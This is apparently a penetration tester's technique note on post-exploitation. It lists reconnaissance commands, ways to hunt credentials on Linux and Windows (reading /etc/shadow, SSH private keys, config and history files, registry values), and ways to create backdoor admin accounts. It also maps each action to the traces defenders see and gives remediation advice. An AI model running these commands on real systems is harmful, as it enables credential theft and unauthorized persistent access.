---
title: "Post-Shell Actions"
created: 2026-03-11
updated: 2026-12-24
type: technique
tags: [technique, exploitation, shells, post-exploitation]
---

# Post-Shell Actions

What to do in the first minutes on a host: find out where you are, look for credentials, and keep access where the engagement allows it.

---

## First: Where Am I?

Answer four questions before you change anything. They decide every later step, and they are the first lines of your notes.

| Question | Linux | Windows |
|----------|-------|---------|
| Who am I, and with which rights? | `id`, `sudo -l` | `whoami /all` |
| Which machine is this? | `hostname`, `uname -a`, `cat /etc/os-release` | `hostname`, `systeminfo` |
| Which networks does it reach? | `ip a`, `ip route`, `ss -tlnp` | `ipconfig /all`, `netstat -ano` |
| What runs here, and who is logged in? | `ps aux`, `w` | `tasklist /svc`, `query user` |

- **A second network interface** often means a way into another network, see [[Post-Shell Actions#Upgrading Access|Upgrading Access]].
- **Ports that listen only on `127.0.0.1`** are services you couldn't see from outside. Local databases and admin panels are often there.
- **A container?** A `/.dockerenv` file, a hostname of random hex characters (Docker uses the container ID unless told otherwise) or almost no processes in `ps` point to one. Files and users you find then belong to the container, not to the host.
- **Write down the time** of each action and each file you create. The defenders will ask, and you need the list for the cleanup.

---

## Linux: Credential Hunting

### SSH keys

```bash
find / \( -name "id_rsa" -o -name "id_ed25519" -o -name "id_ecdsa" \) 2>/dev/null
find / -name "authorized_keys" 2>/dev/null
ls -la /home/*/.ssh/
```

If you find a private key, copy it to your machine and use it directly:

```bash
chmod 600 id_rsa
ssh -i id_rsa user@target
```

### Readable password files

```bash
cat /etc/shadow          # hashes — needs root or misconfigured permissions
cat /etc/passwd          # check for password hashes in field 2 (old systems)
```

A writable `/etc/passwd` or `/etc/shadow` lets you add your own user or replace a hash.

### Credentials in files

```bash
grep -ri "password" /home/ 2>/dev/null
grep -ri "password" /var/www/ 2>/dev/null
grep -ri "password" /opt/ 2>/dev/null
find / -name "*.conf" -exec grep -l "pass" {} \; 2>/dev/null
cat /var/www/html/wp-config.php     # WordPress DB creds
cat /var/www/html/.env              # Laravel/Node app secrets
```

### History files

```bash
cat /home/*/.bash_history
cat /root/.bash_history
cat /home/*/.mysql_history
```

---

## Windows: Credential Hunting

### Registry passwords

```cmd
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon"
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s
reg query "HKLM\SOFTWARE\RealVNC" /s
```

VNC servers frequently store passwords in the registry in plaintext or weak encoding.

### Service credentials in files

```cmd
type "C:\Program Files\FileZilla Server\FileZilla Server.xml"
type "C:\xampp\FileZilla Server\FileZilla Server.xml"
type C:\Windows\Panther\Unattend.xml
type C:\Windows\Panther\unattended.xml
```

FileZilla credentials may be plaintext or MD5 depending on version. Unattend files contain deployment passwords (often base64-encoded, not encrypted).

### Saved credentials

```cmd
cmdkey /list
runas /savecred /user:admin cmd.exe
```

---

## Creating a Persistent Account

When you have SYSTEM or admin-level access and need a way back in. On a client engagement, do this only if the rules of engagement allow it, use a strong unique password, write down the account and the time, and remove it at the end. New accounts are also easy to spot: Windows logs event **4720** when one is created.

### Linux

```bash
useradd -m -s /bin/bash newuser
echo 'newuser:Harbor-Slate-27' | chpasswd
usermod -aG sudo newuser        # wheel on RHEL and Fedora
```

### Windows

```cmd
net user newuser Harbor-Slate-27 /add
net localgroup administrators newuser /add
```

Then connect via RDP, WinRM, SSH, or any remote access service running on the box.

---

## What the Defender Sees

Everything on this page falls under *Unsecured Credentials* (T1552) and *Create Account* (T1136) in ATT&CK, and none of it is quiet:

| Action | Trace |
|--------|-------|
| `find /` and `grep -r` over the whole disk | Thousands of file reads by a web server or service account within seconds, and "Permission denied" for the folders it may not open |
| Reading private keys, `.bash_history`, `/etc/shadow` | A process that has no reason to touch them. Easy to alert on, because normal use is rare |
| `reg query` for `password` and Winlogon | Registry reads by a process that isn't part of Windows or the application |
| A new account | Windows event 4720, on Linux an entry from `useradd` in the authentication log |

**What to recommend:** no passwords in files and registry values, a passphrase on every private key, least privilege for service accounts, and an audit that looks for forgotten secrets before an attacker does.

---

## Upgrading Access

| Current Access | Next Step |
|---------------|-----------|
| Web shell (www-data) | Reverse shell → find privesc vector |
| Low-privilege shell | Hunt credentials, check sudo -l, SUID binaries |
| Local admin / root | Dump hashes, create accounts, pivot to other hosts |
| SSH keys found | Direct SSH login — more stable than a reverse shell |

---

## Related Notes

- [[Shells and Listeners]] — getting and stabilising a shell
- [[Web Shells]] — upgrading web shell to reverse shell
- [[Meterpreter]] — automated credential harvesting (hashdump, kiwi)
- [[History, Config and SSH Files]] — more Linux credential locations
- [[Passwords Usual Spots]] — more Windows credential locations

## References

- [MITRE ATT&CK: Unsecured Credentials (T1552)](https://attack.mitre.org/techniques/T1552/)
- [MITRE ATT&CK: Create Account (T1136)](https://attack.mitre.org/techniques/T1136/)
